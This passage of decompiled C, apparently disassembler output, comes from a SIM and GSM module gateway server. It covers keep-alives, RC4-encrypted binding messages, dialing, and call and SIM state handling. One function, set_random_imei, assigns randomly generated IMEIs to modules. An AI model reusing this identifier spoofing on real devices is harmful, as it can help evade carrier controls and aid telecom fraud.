      handle_module_sms_limit(param_1,iVar3,param_2,param_3);
    }
    else if ((cVar2 == '\x02') && (cVar1 == 'G')) {
      handle_module_log(param_1,iVar3,param_2,param_3,iVar4);
    }
    else if ((cVar2 == '\x02') && (cVar1 == 'H')) {
      handle_module_imei(param_1,iVar3,param_2,param_3,iVar4);
    }
    else if ((cVar2 == '\x02') && (cVar1 == 'J')) {
      handle_module_imsi(param_1,iVar3,param_2,param_3);
    }
    else if ((cVar2 == '\x01') && (cVar1 == 'L')) {
      handle_sim_imsi(param_1,iVar3,param_2,param_3);
    }
    else if ((cVar2 == '\x01') && (cVar1 == 'M')) {
      handle_sim_iccid(param_1,iVar3,param_2,param_3);
    }
    else if ((cVar2 == '\x02') && (cVar1 == 'I')) {
      handle_module_smsid(param_1,iVar3,param_2,param_3);
    }
    else if ((cVar2 == '\x01') && ((cVar1 == '\v' || (cVar1 == '\n')))) {
      handle_sim_state(param_1,cVar1,iVar3,param_2,param_3);
    }
    else if (cVar1 == 'd') {
      handle_network_checking_ack(param_1,0,iVar3,cVar2,iVar4,param_2);
    }
    else if (cVar1 == ']') {
      handle_dev_enable(param_1,iVar3,cVar2,param_2);
    }
    else if (cVar1 == -0x36) {
      handle_single_port_check(param_1,param_4,param_5,param_2,param_3,param_7,param_8,param_6);
    }
    else {
      handle_msg(param_1,iVar3,cVar2,param_2,param_3,iVar4);
    }
  }
  else if (param_6 == 1) {
    if (param_8 == 0) {
      local_28 = svr_tcp_callback;
    }
    else {
      local_28 = svr_tcp_callback_rc4;
    }
    unregister_sock(param_7,param_1,local_28);
    close(param_7);
  }
  return;
}



/* FUNCTION send_binding_state @ 080583d6 */

void send_binding_state(int *param_1)

{
  ssize_t sVar1;
  size_t local_9c;
  undefined4 local_90;
  size_t local_8c;
  undefined2 local_88 [4];
  undefined1 uStack_80;
  int local_10;
  
  memset(&local_90,0,0x80);
  local_90 = 0x43215678;
  local_8c = param_1[10];
  local_88[0] = 0x5a;
  local_9c = 0xc;
  if (param_1[0x17] != 0) {
    if (param_1[0xe] == 1) {
      memmove(local_88,&local_8c,8);
      local_9c = 0x10;
      uStack_80 = 0;
      local_8c = local_9c;
    }
    rc4_crypt(&local_90,local_9c,param_1[0x17]);
  }
  local_10 = *param_1;
  if (param_1[0xe] == 1) {
    sVar1 = send(param_1[0xf],&local_90,local_9c,0x40);
    if (sVar1 < 0) {
      logsyserr(0,"send_binding_state","svr.c",0x15c);
      if (param_1[7] != 0) {
        start_timer(param_1[7],0xffffffff);
      }
    }
    else {
      param_1[0x1e] = 0;
    }
  }
  else {
    sVar1 = sendto(param_1[0xf],&local_90,local_9c,0x40,(sockaddr *)(param_1 + 0x10),param_1[0x14]);
    if (sVar1 < 0) {
      logsyserr(0,"send_binding_state","svr.c",0x164);
      *(int *)(local_10 + 0x20) = *(int *)(local_10 + 0x20) + -1;
      if (*(int *)(local_10 + 0x20) < 1) {
        reopen_sock(local_10,param_1);
      }
    }
    else {
      *(undefined4 *)(local_10 + 0x20) = 0x32;
    }
  }
  return;
}



/* FUNCTION send_binding_state2 @ 0805863b */

void send_binding_state2(int *param_1,undefined2 param_2)

{
  ssize_t sVar1;
  size_t local_9c;
  undefined4 local_90;
  size_t local_8c;
  undefined2 local_88;
  undefined2 local_86;
  undefined1 uStack_80;
  int local_10;
  
  memset(&local_90,0,0x80);
  local_90 = 0x43215678;
  local_8c = param_1[10];
  local_88 = 0x5b;
  local_9c = 0xc;
  local_86 = param_2;
  if (param_1[0x17] != 0) {
    if (param_1[0xe] == 1) {
      memmove(&local_88,&local_8c,8);
      local_9c = 0x10;
      uStack_80 = 0;
      local_8c = local_9c;
    }
    rc4_crypt(&local_90,local_9c,param_1[0x17]);
  }
  local_10 = *param_1;
  if (param_1[0xe] == 1) {
    sVar1 = send(param_1[0xf],&local_90,local_9c,0x40);
    if (sVar1 < 0) {
      logsyserr(0,"send_binding_state2","svr.c",0x183);
    }
  }
  else {
    sVar1 = sendto(param_1[0xf],&local_90,local_9c,0x40,(sockaddr *)(param_1 + 0x10),param_1[0x14]);
    if (sVar1 < 0) {
      logsyserr(0,"send_binding_state2","svr.c",0x189);
      *(int *)(local_10 + 0x20) = *(int *)(local_10 + 0x20) + -1;
      if (*(int *)(local_10 + 0x20) < 1) {
        reopen_sock(local_10,param_1);
      }
    }
    else {
      *(undefined4 *)(local_10 + 0x20) = 0x32;
    }
  }
  return;
}



/* FUNCTION send_dev_disable @ 0805888c */

void send_dev_disable(int *param_1,undefined2 param_2)

{
  ssize_t sVar1;
  size_t local_9c;
  undefined4 local_90;
  size_t local_8c;
  undefined2 local_88;
  undefined2 local_86;
  undefined1 uStack_80;
  int local_10;
  
  memset(&local_90,0,0x80);
  local_90 = 0x43215678;
  local_8c = param_1[10];
  local_88 = 0x5c;
  local_9c = 0xc;
  local_86 = param_2;
  dlog(0,"send_dev_disable","svr.c",0x1a4,"send disable id=%d, disable=%d",param_1[10],param_2);
  if (param_1[0x17] != 0) {
    if (param_1[0xe] == 1) {
      memmove(&local_88,&local_8c,8);
      local_9c = 0x10;
      uStack_80 = 0;
      local_8c = local_9c;
    }
    rc4_crypt(&local_90,local_9c,param_1[0x17]);
  }
  local_10 = *param_1;
  if (param_1[0xe] == 1) {
    sVar1 = send(param_1[0xf],&local_90,local_9c,0x40);
    if (sVar1 < 0) {
      logsyserr(0,"send_dev_disable","svr.c",0x1a9);
      if (param_1[7] != 0) {
        start_timer(param_1[7],0xffffffff);
      }
    }
    else {
      param_1[0x1e] = 0;
    }
  }
  else {
    sVar1 = sendto(param_1[0xf],&local_90,local_9c,0x40,(sockaddr *)(param_1 + 0x10),param_1[0x14]);
    if (sVar1 < 0) {
      logsyserr(0,"send_dev_disable","svr.c",0x1b1);
      *(int *)(local_10 + 0x20) = *(int *)(local_10 + 0x20) + -1;
      if (*(int *)(local_10 + 0x20) < 1) {
        reopen_sock(local_10,param_1);
      }
    }
    else {
      *(undefined4 *)(local_10 + 0x20) = 0x32;
    }
  }
  return;
}



/* FUNCTION send_dev_disable2 @ 08058b54 */

void send_dev_disable2(int param_1,sockaddr *param_2,socklen_t param_3,size_t param_4,
                      undefined2 param_5,int param_6,int param_7)

{
  ssize_t sVar1;
  size_t local_90;
  undefined4 local_84;
  size_t local_80;
  undefined2 local_7c;
  undefined2 local_7a;
  undefined1 uStack_74;
  
  memset(&local_84,0,0x80);
  local_84 = 0x43215678;
  local_80 = param_4;
  local_7c = 0x5c;
  local_90 = 0xc;
  local_7a = param_5;
  if (param_7 != 0) {
    if (param_6 == 1) {
      memmove(&local_7c,&local_80,8);
      local_90 = 0x10;
      uStack_74 = 0;
      local_80 = local_90;
    }
    rc4_crypt(&local_84,local_90,param_7);
  }
  if (param_6 == 1) {
    sVar1 = send(param_1,&local_84,local_90,0x40);
    if (sVar1 < 0) {
      logsyserr(0,"send_dev_disable2","svr.c",0x1ce);
    }
  }
  else {
    sVar1 = sendto(param_1,&local_84,local_90,0x40,param_2,param_3);
    if (sVar1 < 0) {
      logsyserr(0,"send_dev_disable2","svr.c",0x1d3);
    }
  }
  return;
}



/* FUNCTION cli_dialing @ 08058d0d */

void cli_dialing(int *param_1,char *param_2,undefined2 param_3)

{
  char cVar1;
  ssize_t sVar2;
  uint uVar3;
  char *pcVar4;
  char *pcVar5;
  size_t local_a0;
  undefined4 local_94;
  size_t local_90;
  undefined2 local_8c;
  undefined2 local_8a;
  char acStack_88 [116];
  int local_14;
  
  memset(&local_94,0,0x80);
  local_94 = 0x43215678;
  local_90 = param_1[10];
  local_8c = 0x83;
  uVar3 = 0xffffffff;
  pcVar4 = param_2;
  do {
    if (uVar3 == 0) break;
    uVar3 = uVar3 - 1;
    cVar1 = *pcVar4;
    pcVar4 = pcVar4 + 1;
  } while (cVar1 != '\0');
  uVar3 = ~uVar3;
  pcVar4 = param_2;
  pcVar5 = acStack_88;
  while (uVar3 = uVar3 - 1, uVar3 != 0) {
    *pcVar5 = *pcVar4;
    pcVar4 = pcVar4 + 1;
    pcVar5 = pcVar5 + 1;
  }
  uVar3 = 0xffffffff;
  do {
    if (uVar3 == 0) break;
    uVar3 = uVar3 - 1;
    cVar1 = *param_2;
    param_2 = param_2 + 1;
  } while (cVar1 != '\0');
  uVar3 = ~uVar3;
  local_a0 = uVar3 + 0xb;
  local_8a = param_3;
  if (param_1[0x17] != 0) {
    if (param_1[0xe] == 1) {
      memmove(&local_8c,&local_90,uVar3 + 7);
      local_a0 = uVar3 + 0xf;
      local_90 = local_a0;
      acStack_88[uVar3 + 3] = '\0';
    }
    rc4_crypt(&local_94,local_a0,param_1[0x17]);
  }
  local_14 = *param_1;
  if (param_1[0xe] == 1) {
    sVar2 = send(param_1[0xf],&local_94,local_a0,0x40);
    if (sVar2 < 0) {
      logsyserr(0,"cli_dialing","svr.c",0x1ed);
      if (param_1[7] != 0) {
        start_timer(param_1[7],0xffffffff);
      }
    }
    else {
      param_1[0x1e] = 0;
    }
  }
  else {
    sVar2 = sendto(param_1[0xf],&local_94,local_a0,0x40,(sockaddr *)(param_1 + 0x10),param_1[0x14]);
    if (sVar2 < 0) {
      logsyserr(0,"cli_dialing","svr.c",0x1f5);
      *(int *)(local_14 + 0x20) = *(int *)(local_14 + 0x20) + -1;
      if (*(int *)(local_14 + 0x20) < 1) {
        reopen_sock(local_14,param_1);
      }
    }
    else {
      *(undefined4 *)(local_14 + 0x20) = 0x32;
    }
  }
  return;
}



/* FUNCTION cli_auto_dial @ 08058feb */

void cli_auto_dial(int param_1,int param_2,undefined4 param_3,undefined2 param_4)

{
  int iVar1;
  int local_c;
  
  local_c = datalist_first(*(undefined4 *)(param_1 + 8));
  while( true ) {
    if (local_c == 0) {
      return;
    }
    iVar1 = datalist_itdata(local_c);
    if ((iVar1 != 0) && (*(int *)(iVar1 + 0x28) == param_2)) break;
    local_c = datalist_next(local_c);
  }
  cli_dialing(iVar1,param_3,param_4);
  return;
}



/* FUNCTION handle_keep_alive @ 08059057 */

void handle_keep_alive(int param_1,undefined4 param_2,char param_3,char param_4,void *param_5,
                      size_t param_6,undefined4 *param_7,undefined4 param_8,int param_9,int param_10
                      ,int param_11)

{
  char cVar1;
  int iVar2;
  char *pcVar3;
  ssize_t sVar4;
  uint uVar5;
  char *local_50;
  undefined4 local_4c;
  char *local_48;
  undefined4 local_44;
  code *local_40;
  int local_24;
  undefined4 local_1c;
  undefined4 local_18;
  undefined4 local_14;
  
  if (param_4 == '\x01') {
    local_50 = "SIM";
  }
  else {
    local_50 = "Module";
  }
  dlog(0,"handle_keep_alive","svr.c",0x210,"%s%d keep alive",local_50,param_2);
  if (param_4 == '\x01') {
    local_4c = *(undefined4 *)(param_1 + 4);
  }
  else {
    local_4c = *(undefined4 *)(param_1 + 8);
  }
  local_24 = search_exist_id(local_4c,param_2);
  if (local_24 == 0) {
    local_24 = client_create(param_1,param_2,param_4,param_5,param_7,param_8,param_9,param_10,
                             param_11);
    if (local_24 == 0) {
      return;
    }
    if (param_4 == '\x01') {
      local_48 = "SIM";
    }
    else {
      local_48 = "MODULE";
    }
    dlog(0,"handle_keep_alive","svr.c",0x214,"client%d create! type=%s",
         *(undefined4 *)(local_24 + 0x28),local_48);
    if (param_4 == '\x01') {
      local_44 = *(undefined4 *)(param_1 + 4);
    }
    else {
      local_44 = *(undefined4 *)(param_1 + 8);
    }
    datalist_append(local_44,local_24);
    if (*(int *)(local_24 + 0x34) == 0) {
      if ((local_scheduler == 0) || (sche_mode != 1)) {
        scheduler(param_1);
      }
      else {
        scheduler_fixed(param_1);
      }
    }
    else {
      scheduler_fixed2(param_1);
    }
  }
  else {
    iVar2 = md5cmp(*(undefined4 *)(local_24 + 0x54),param_5);
    if (iVar2 != 0) {
      if (param_9 != 1) {
        return;
      }
      if (param_11 == 0) {
        local_40 = svr_tcp_callback;
      }
      else {
        local_40 = svr_tcp_callback_rc4;
      }
      unregister_sock(param_10,param_1,local_40);
      close(param_10);
      return;
    }
    if (*(char *)(local_24 + 0xb2) != '\0') {
      cli_expiry(local_24);
      return;
    }
    *(int *)(local_24 + 0x38) = param_9;
    *(int *)(local_24 + 0x3c) = param_10;
    if (((param_11 == 0) || (*(int *)(local_24 + 0x5c) != 0)) || (*(int *)(param_1 + 0x28) == 0)) {
      if ((param_11 == 0) && (*(int *)(local_24 + 0x5c) != 0)) {
        free(*(void **)(local_24 + 0x5c));
        *(undefined4 *)(local_24 + 0x5c) = 0;
      }
    }
    else {
      pcVar3 = strdup(*(char **)(param_1 + 0x28));
      *(char **)(local_24 + 0x5c) = pcVar3;
    }
    if (param_9 == 0) {
      *(undefined4 *)(local_24 + 0x40) = *param_7;
      *(undefined4 *)(local_24 + 0x44) = param_7[1];
      *(undefined4 *)(local_24 + 0x48) = param_7[2];
      *(undefined4 *)(local_24 + 0x4c) = param_7[3];
      *(undefined4 *)(local_24 + 0x50) = param_8;
    }
    send_dev_state(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(local_24 + 0x28),
                   *(undefined1 *)(local_24 + 0x32),0xb);
    if (((param_3 == '\x03') && (param_4 == '\x02')) && (*(int *)(local_24 + 0x60) != 0)) {
      iVar2 = *(int *)(local_24 + 0x60);
      local_1c = 0xffffffff;
      local_18 = 0xffffffff;
      local_14 = 0xffffffff;
      send_binding_state2(local_24,1);
      if (*(int *)(iVar2 + 0x98) != 0) {
        local_1c = *(undefined4 *)(*(int *)(iVar2 + 0x98) + 0x1c);
        local_18 = *(undefined4 *)(*(int *)(iVar2 + 0x98) + 0x20);
        local_14 = *(undefined4 *)(*(int *)(iVar2 + 0x98) + 0x28);
      }
      send_limit_time(local_24,0x2d,*(undefined4 *)(iVar2 + 0x7c),*(undefined4 *)(iVar2 + 0x80),
                      local_1c,local_18,(int)*(char *)(iVar2 + 0x88),(int)*(char *)(iVar2 + 0x89),
                      (int)*(char *)(iVar2 + 0x8a),(int)*(char *)(iVar2 + 0x8b),1);
      send_limit_sms(local_24,0x2e,*(undefined4 *)(iVar2 + 0x84),local_14,1);
      if ((*(char *)(local_24 + 0xa4) == '\x02') &&
         (*(int *)(*(int *)(local_24 + 0x60) + 0x58) != 0)) {
        uVar5 = 0xffffffff;
        pcVar3 = *(char **)(*(int *)(local_24 + 0x60) + 0x58);
        do {
          if (uVar5 == 0) break;
          uVar5 = uVar5 - 1;
          cVar1 = *pcVar3;
          pcVar3 = pcVar3 + 1;
        } while (cVar1 != '\0');
        send_ctl_msg(local_24,0x2b,*(undefined4 *)(*(int *)(local_24 + 0x60) + 0x58),~uVar5 - 1,1);
        send_ctl_msg(local_24,0x28,0,0,1);
      }
    }
  }
  if (*(int *)(local_24 + 0x5c) != 0) {
    if (*(int *)(local_24 + 0x38) == 1) {
      memmove((void *)((int)param_5 + 8),(void *)((int)param_5 + 4),param_6 - 4);
      param_6 = param_6 + 4;
      *(size_t *)((int)param_5 + 4) = param_6;
      *(undefined1 *)(param_6 + (int)param_5) = 0;
    }
    rc4_crypt(param_5,param_6,*(undefined4 *)(local_24 + 0x5c));
  }
  if (*(int *)(local_24 + 0x38) == 1) {
    sVar4 = send(*(int *)(local_24 + 0x3c),param_5,param_6,0x40);
    if (sVar4 < 0) {
      logsyserr(0,"handle_keep_alive","svr.c",0x248);
      if (*(int *)(local_24 + 0x1c) == 0) {
        return;
      }
      start_timer(*(undefined4 *)(local_24 + 0x1c),0xffffffff);
      return;
    }
    *(undefined4 *)(local_24 + 0x78) = 0;
  }
  else {
    sVar4 = sendto(*(int *)(local_24 + 0x3c),param_5,param_6,0x40,(sockaddr *)(local_24 + 0x40),
                   *(socklen_t *)(local_24 + 0x50));
    if (sVar4 < 0) {
      logsyserr(0,"handle_keep_alive","svr.c",0x250);
      *(int *)(param_1 + 0x20) = *(int *)(param_1 + 0x20) + -1;
      if (*(int *)(param_1 + 0x20) < 1) {
        reopen_sock(param_1,local_24);
        return;
      }
    }
    else {
      *(undefined4 *)(param_1 + 0x20) = 0x32;
    }
  }
  start_timer(*(undefined4 *)(local_24 + 4),0xffffffff);
  if (((param_4 == '\x02') && (*(int *)(local_24 + 0x60) == 0)) &&
     (*(char *)(local_24 + 0xb2) == '\0')) {
    send_binding_state(local_24);
  }
  return;
}



/* FUNCTION handle_keep_alive_no_binding @ 0805972b */

void handle_keep_alive_no_binding
               (int param_1,undefined4 param_2,undefined4 param_3,char param_4,void *param_5,
               size_t param_6,undefined4 *param_7,undefined4 param_8,int param_9,int param_10,
               int param_11)

{
  int iVar1;
  char *pcVar2;
  ssize_t sVar3;
  undefined4 local_34;
  char *local_30;
  undefined4 local_2c;
  code *local_28;
  int local_10;
  
  if (param_4 == '\x01') {
    local_34 = *(undefined4 *)(param_1 + 4);
  }
  else {
    local_34 = *(undefined4 *)(param_1 + 8);
  }
  local_10 = search_exist_id(local_34,param_2);
  if (local_10 == 0) {
    local_10 = client_create(param_1,param_2,param_4,param_5,param_7,param_8,param_9,param_10,
                             param_11);
    if (local_10 == 0) {
      return;
    }
    if (param_4 == '\x01') {
      local_30 = "SIM";
    }
    else {
      local_30 = "MODULE";
    }
    dlog(0,"handle_keep_alive_no_binding","svr.c",0x265,"client%d create! type=%s",
         *(undefined4 *)(local_10 + 0x28),local_30);
    if (param_4 == '\x01') {
      local_2c = *(undefined4 *)(param_1 + 4);
    }
    else {
      local_2c = *(undefined4 *)(param_1 + 8);
    }
    datalist_append(local_2c,local_10);
    *(undefined1 *)(local_10 + 0xb2) = 1;
  }
  else {
    iVar1 = md5cmp(*(undefined4 *)(local_10 + 0x54),param_5);
    if (iVar1 != 0) {
      if (param_9 != 1) {
        return;
      }
      if (param_11 == 0) {
        local_28 = svr_tcp_callback;
      }
      else {
        local_28 = svr_tcp_callback_rc4;
      }
      unregister_sock(param_10,param_1,local_28);
      close(param_10);
      return;
    }
    if (*(int *)(local_10 + 0x60) != 0) {
      cli_expiry(local_10);
      return;
    }
    *(int *)(local_10 + 0x38) = param_9;
    *(int *)(local_10 + 0x3c) = param_10;
    *(undefined1 *)(local_10 + 0xb2) = 1;
    if (((param_11 == 0) || (*(int *)(local_10 + 0x5c) != 0)) || (*(int *)(param_1 + 0x28) == 0)) {
      if ((param_11 == 0) && (*(int *)(local_10 + 0x5c) != 0)) {
        free(*(void **)(local_10 + 0x5c));
        *(undefined4 *)(local_10 + 0x5c) = 0;
      }
    }
    else {
      pcVar2 = strdup(*(char **)(param_1 + 0x28));
      *(char **)(local_10 + 0x5c) = pcVar2;
    }
    if (param_9 == 0) {
      *(undefined4 *)(local_10 + 0x40) = *param_7;
      *(undefined4 *)(local_10 + 0x44) = param_7[1];
      *(undefined4 *)(local_10 + 0x48) = param_7[2];
      *(undefined4 *)(local_10 + 0x4c) = param_7[3];
      *(undefined4 *)(local_10 + 0x50) = param_8;
    }
    send_dev_state(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(local_10 + 0x28),
                   *(undefined1 *)(local_10 + 0x32),0xb);
  }
  if (*(int *)(local_10 + 0x5c) != 0) {
    if (*(int *)(local_10 + 0x38) == 1) {
      memmove((void *)((int)param_5 + 8),(void *)((int)param_5 + 4),param_6 - 4);
      param_6 = param_6 + 4;
      *(size_t *)((int)param_5 + 4) = param_6;
      *(undefined1 *)(param_6 + (int)param_5) = 0;
    }
    rc4_crypt(param_5,param_6,*(undefined4 *)(local_10 + 0x5c));
  }
  if (*(int *)(local_10 + 0x38) == 1) {
    sVar3 = send(*(int *)(local_10 + 0x3c),param_5,param_6,0x40);
    if (sVar3 < 0) {
      logsyserr(0,"handle_keep_alive_no_binding","svr.c",0x285);
      if (*(int *)(local_10 + 0x1c) == 0) {
        return;
      }
      start_timer(*(undefined4 *)(local_10 + 0x1c),0xffffffff);
      return;
    }
    *(undefined4 *)(local_10 + 0x78) = 0;
  }
  else {
    sVar3 = sendto(*(int *)(local_10 + 0x3c),param_5,param_6,0x40,(sockaddr *)(local_10 + 0x40),
                   *(socklen_t *)(local_10 + 0x50));
    if (sVar3 < 0) {
      logsyserr(0,"handle_keep_alive_no_binding","svr.c",0x28d);
      *(int *)(param_1 + 0x20) = *(int *)(param_1 + 0x20) + -1;
      if (*(int *)(param_1 + 0x20) < 1) {
        reopen_sock(param_1,local_10);
        return;
      }
    }
    else {
      *(undefined4 *)(param_1 + 0x20) = 0x32;
    }
  }
  start_timer(*(undefined4 *)(local_10 + 4),0xffffffff);
  return;
}



/* FUNCTION handle_limit_time_query @ 08059b6b */

void handle_limit_time_query(int param_1,undefined4 param_2,undefined4 param_3)

{
  int iVar1;
  int iVar2;
  undefined4 local_1c;
  undefined4 local_18;
  undefined4 local_14;
  
  local_1c = 0xffffffff;
  local_18 = 0xffffffff;
  local_14 = 0xffffffff;
  iVar1 = search_exist_id(*(undefined4 *)(param_1 + 8),param_2);
  if (iVar1 != 0) {
    iVar2 = md5cmp(*(undefined4 *)(iVar1 + 0x54),param_3);
    if ((iVar2 == 0) && (*(int *)(iVar1 + 0x60) != 0)) {
      iVar2 = *(int *)(iVar1 + 0x60);
      if (*(int *)(iVar2 + 0x98) != 0) {
        local_1c = *(undefined4 *)(*(int *)(iVar2 + 0x98) + 0x1c);
        local_18 = *(undefined4 *)(*(int *)(iVar2 + 0x98) + 0x20);
        local_14 = *(undefined4 *)(*(int *)(iVar2 + 0x98) + 0x28);
      }
      send_limit_time(iVar1,0x2d,*(undefined4 *)(iVar2 + 0x7c),*(undefined4 *)(iVar2 + 0x80),
                      local_1c,local_18,(int)*(char *)(iVar2 + 0x88),(int)*(char *)(iVar2 + 0x89),
                      (int)*(char *)(iVar2 + 0x8a),(int)*(char *)(iVar2 + 0x8b),1);
      send_limit_sms(iVar1,0x2e,*(undefined4 *)(iVar2 + 0x84),local_14,1);
    }
  }
  return;
}



/* FUNCTION handle_module_call_state @ 08059ce1 */

void handle_module_call_state(int param_1,char param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  int iVar2;
  undefined4 local_20;
  
  iVar1 = search_exist_id(*(undefined4 *)(param_1 + 8),param_3);
  if (iVar1 != 0) {
    iVar2 = md5cmp(*(undefined4 *)(iVar1 + 0x54),param_4);
    if (iVar2 == 0) {
      *(char *)(iVar1 + 0x33) = param_2;
      if (param_2 == '\x15') {
        local_20 = 0x15;
      }
      else {
        local_20 = 0x14;
      }
      send_dev_state(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(iVar1 + 0x28),
                     *(undefined1 *)(iVar1 + 0x32),local_20);
      if (param_2 == '\x15') {
        send_dev_state(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(iVar1 + 0x28),
                       *(undefined1 *)(iVar1 + 0x32),0x1f);
      }
      start_timer(*(undefined4 *)(iVar1 + 4),0xffffffff);
    }
  }
  return;
}



/* FUNCTION handle_module_login_state @ 08059dd1 */

void handle_module_login_state(int param_1,byte param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  int iVar2;
  undefined4 local_40;
  undefined *local_38;
  undefined4 local_1c;
  undefined4 local_18;
  undefined4 local_14;
  
  iVar1 = search_exist_id(*(undefined4 *)(param_1 + 8),param_3);
  if (iVar1 != 0) {
    iVar2 = md5cmp(*(undefined4 *)(iVar1 + 0x54),param_4);
    if (iVar2 == 0) {
      if (param_2 == 0x1f) {
        local_40 = 0x1f;
      }
      else {
        local_40 = 0x1e;
      }
      send_dev_state(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(iVar1 + 0x28),
                     *(undefined1 *)(iVar1 + 0x32),local_40);
      if (param_2 == 0x1e) {
        send_dev_state(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(iVar1 + 0x28),
                       *(undefined1 *)(iVar1 + 0x32),0x14);
      }
      *(uint *)(iVar1 + 0x74) = (uint)param_2;
      start_timer(*(undefined4 *)(iVar1 + 4),0xffffffff);
      if ((param_2 == 0x1f) && (*(int *)(iVar1 + 0x60) != 0)) {
        iVar2 = *(int *)(iVar1 + 0x60);
        local_1c = 0xffffffff;
        local_18 = 0xffffffff;
        local_14 = 0xffffffff;
        send_sys_state(*(undefined4 *)(param_1 + 0x14),*(undefined2 *)(iVar1 + 0x2c),
                       *(undefined4 *)(iVar2 + 0x28),*(undefined4 *)(iVar1 + 0x28),"channel bind");
        if (*(int *)(iVar2 + 0x98) != 0) {
          local_1c = *(undefined4 *)(*(int *)(iVar2 + 0x98) + 0x1c);
          local_18 = *(undefined4 *)(*(int *)(iVar2 + 0x98) + 0x20);
          local_14 = *(undefined4 *)(*(int *)(iVar2 + 0x98) + 0x28);
        }
        send_limit_time(iVar1,0x2d,*(undefined4 *)(iVar2 + 0x7c),*(undefined4 *)(iVar2 + 0x80),
                        local_1c,local_18,(int)*(char *)(iVar2 + 0x88),(int)*(char *)(iVar2 + 0x89),
                        (int)*(char *)(iVar2 + 0x8a),(int)*(char *)(iVar2 + 0x8b),1);
        send_limit_sms(iVar1,0x2e,*(undefined4 *)(iVar2 + 0x84),local_14,1);
      }
      if ((local_scheduler != 0) && (*(int *)(iVar1 + 0x60) != 0)) {
        if (param_2 == 0x1f) {
          local_38 = &DAT_0806a900;
        }
        else {
          local_38 = &DAT_0806a902;
        }
        set_module_state(*(undefined4 *)(*(int *)(iVar1 + 0x60) + 0x28),local_38);
      }
    }
  }
  return;
}



/* FUNCTION set_random_imei @ 0805a068 */

void set_random_imei(undefined4 param_1,int param_2)

{
  long param3;
  long lVar1;
  char *pcVar2;
  char local_90 [128];
  int local_10;
  
  local_10 = 0;
  memset(local_90,0,0x80);
  if (*(char *)(param_2 + 0x32) == '\x01') {
    if (*(int *)(param_2 + 0x58) != 0) {
      free(*(void **)(param_2 + 0x58));
    }
    param3 = random();
    lVar1 = random();
    sprintf(local_90,"%.4d%.10d",lVar1 % 10000,param3);
    pcVar2 = strdup(local_90);
    *(char **)(param_2 + 0x58) = pcVar2;
    local_10 = get_dev(param_1,*(undefined4 *)(param_2 + 0x28),1);
    if (local_10 != 0) {
      if (*(int *)(local_10 + 0x30) != 0) {
        free(*(void **)(local_10 + 0x30));
      }
      pcVar2 = strdup(local_90);
      *(char **)(local_10 + 0x30) = pcVar2;
    }
  }
  return;
}



/* FUNCTION handle_sim_state @ 0805a19e */

void handle_sim_state(int param_1,char param_2,undefined4 param_3,void *param_4,size_t param_5)

{
  int iVar1;
  ssize_t sVar2;
  int local_14;
  
  local_14 = search_exist_id(*(undefined4 *)(param_1 + 4),param_3);
  if ((local_14 != 0) && (iVar1 = md5cmp(*(undefined4 *)(local_14 + 0x54),param_4), iVar1 == 0)) {
    if (param_2 == '\v') {
      if (*(char *)(local_14 + 0xa4) == '\x03') {
        set_random_imei(param_1,local_14);
      }
      if (*(int *)(local_14 + 0x60) == 0) {
        cli_expiry(local_14);
        local_14 = 0;
      }
      if ((local_scheduler != 0) && (sche_mode == 1)) {
        return;
      }
      scheduler_force2(param_1);
      if (local_14 == 0) {
        return;
      }
    }
    else if (param_2 == '\n') {
      if ((local_scheduler == 0) || (sche_mode != 1)) {
        scheduler_force2(param_1);
      }
      else {
        scheduler_fixed(param_1);
      }
    }
    if (*(int *)(local_14 + 0x60) != 0) {
      iVar1 = *(int *)(local_14 + 0x60);
      *(undefined4 *)((int)param_4 + 4) = *(undefined4 *)(iVar1 + 0x28);
      if (*(int *)(iVar1 + 0x5c) != 0) {
        if (*(int *)(iVar1 + 0x38) == 1) {
          memmove((void *)((int)param_4 + 8),(void *)((int)param_4 + 4),param_5 - 4);
          param_5 = param_5 + 4;
          *(size_t *)((int)param_4 + 4) = param_5;
          *(undefined1 *)(param_5 + (int)param_4) = 0;
        }
        rc4_crypt(param_4,param_5,*(undefined4 *)(iVar1 + 0x5c));
      }
      if (*(int *)(iVar1 + 0x38) == 1) {
        sVar2 = send(*(int *)(iVar1 + 0x3c),param_4,param_5,0x40);
        if ((sVar2 < 0) &&
           (logsyserr(0,"handle_sim_state","svr.c",0x309), *(int *)(iVar1 + 0x1c) != 0)) {
          start_timer(*(undefined4 *)(iVar1 + 0x1c),0xffffffff);
        }
        *(undefined4 *)(iVar1 + 0x78) = 0;
      }
      else {
        sVar2 = sendto(*(int *)(iVar1 + 0x3c),param_4,param_5,0x40,(sockaddr *)(iVar1 + 0x40),
                       *(socklen_t *)(iVar1 + 0x50));
        if (sVar2 < 0) {
          logsyserr(0,"handle_sim_state","svr.c",0x310);
          *(int *)(param_1 + 0x20) = *(int *)(param_1 + 0x20) + -1;
          if (*(int *)(param_1 + 0x20) < 1) {
            reopen_sock(param_1,iVar1);
            return;
          }
        }
        else {
          *(undefined4 *)(param_1 + 0x20) = 0x32;
        }
      }
      if (param_2 == '\v') {
        cli_expiry(local_14);
      }
    }
  }
  return;
}



/* FUNCTION handle_module_call_limit @ 0805a467 */

void handle_module_call_limit(int param_1,undefined4 param_2,int param_3)

{
  int iVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  undefined4 uVar5;
  undefined4 uVar6;
  int iVar7;
  int iVar8;
  int iVar9;
  int local_3c;
  int local_38;
  
  iVar7 = search_exist_id(*(undefined4 *)(param_1 + 8),param_2);
  if (iVar7 != 0) {
    iVar8 = md5cmp(*(undefined4 *)(iVar7 + 0x54),param_3);
    if ((iVar8 == 0) && (*(int *)(iVar7 + 0x60) != 0)) {
      iVar8 = *(int *)(iVar7 + 0x60);
      iVar1 = *(int *)(param_3 + 0x20);
      iVar2 = *(int *)(param_3 + 0x24);
      iVar3 = *(int *)(param_3 + 0x28);
      uVar4 = *(undefined4 *)(param_3 + 0x2c);
      uVar5 = *(undefined4 *)(param_3 + 0x30);
      uVar6 = *(undefined4 *)(param_3 + 0x34);
      iVar9 = get_dev(param_1,*(undefined4 *)(iVar8 + 0x28),1);
      if (iVar9 != 0) {
        *(int *)(iVar9 + 0x20) = iVar1;
      }
